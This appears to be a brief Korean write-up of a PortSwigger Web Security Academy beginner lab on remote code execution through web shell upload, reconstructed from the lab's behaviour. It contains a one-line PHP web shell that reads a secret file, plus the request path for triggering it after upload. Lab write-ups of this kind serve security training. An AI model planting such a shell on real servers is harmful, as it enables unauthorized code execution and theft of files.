# 웹 셸 업로드를 통한 원격 코드 실행

- 원문: [Lab](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

웹 셸 업로드로 원격 코드 실행.

## 풀이

```
shell.php:  <?php echo file_get_contents('/home/carlos/secret'); ?>
```

업로드 후 `/files/avatars/shell.php`를 요청해 실행.

## 포인트

- 업로드 디렉터리에서 PHP가 실행되는 기본형.
